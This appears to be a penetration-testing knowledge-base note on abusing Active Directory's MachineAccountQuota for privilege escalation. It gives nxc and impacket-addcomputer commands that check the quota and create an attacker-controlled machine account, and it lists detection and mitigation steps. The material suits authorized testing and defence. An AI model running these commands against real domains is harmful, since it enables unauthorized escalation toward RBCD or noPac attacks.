---
note_id: AD-4B-01
title: "MachineAccountQuota abuse"
type: technique
phase: privesc
mitre: [T1136.002]
impact_tier: standard
state_modifying: false
tools: [powermad, impacket]
canvas_node_id: 9bd3b6082ac9
tags: [active-directory, technique, phase/privesc, mitre/T1136.002]
---

# MachineAccountQuota abuse

**MITRE:** `T1136.002`  |  **Phase:** `privesc`  |  **Tools:** `powermad`, `impacket`
> **Detection:** Unusual volume of computer-object creation from one user.

---

### Affected object / attribute
**`ms-DS-MachineAccountQuota`** on the domain object (default **10**).

### Concept (deep)
Any authenticated user can create machine accounts — the prerequisite for **RBCD**, **Shadow Credentials**, **noPac**.

### Commands
```bash
# ── Check MAQ ────────────────────────────────────────────────────────
nxc ldap 10.10.10.5 -u lowpriv -p 'Password123!' -M maq

# ── Create a machine account ─────────────────────────────────────────
impacket-addcomputer -computer-name 'PWN$' -computer-pass 'Pwn123!' \
  -dc-ip 10.10.10.5 corp.local/lowpriv:'Password123!'
```

### Detection and defensive measures
**4741** machine account creation by non-machine principals; set MAQ to **0** and delegate creation to a tier-0 group.

---

## Connections
- **Parent MOC:** [[04b - Delegation, Kerberos & Machine Quota]]
- **Downstream / Next Steps:** [[Resource-Based Constrained Delegation (RBCD)]] *(add computer (PWN$))*, [[noPac (sAMAccountName spoofing)]] *(rename sAMAccountName)*
- **Related Concepts:** [[Resource-Based Constrained Delegation (RBCD)]], [[noPac (sAMAccountName spoofing)]], [[Shadow Credentials attack]]
- **Tools Used:** [[Powermad]], [[impacket]]
- **Visual Map:** [[AD.canvas]]
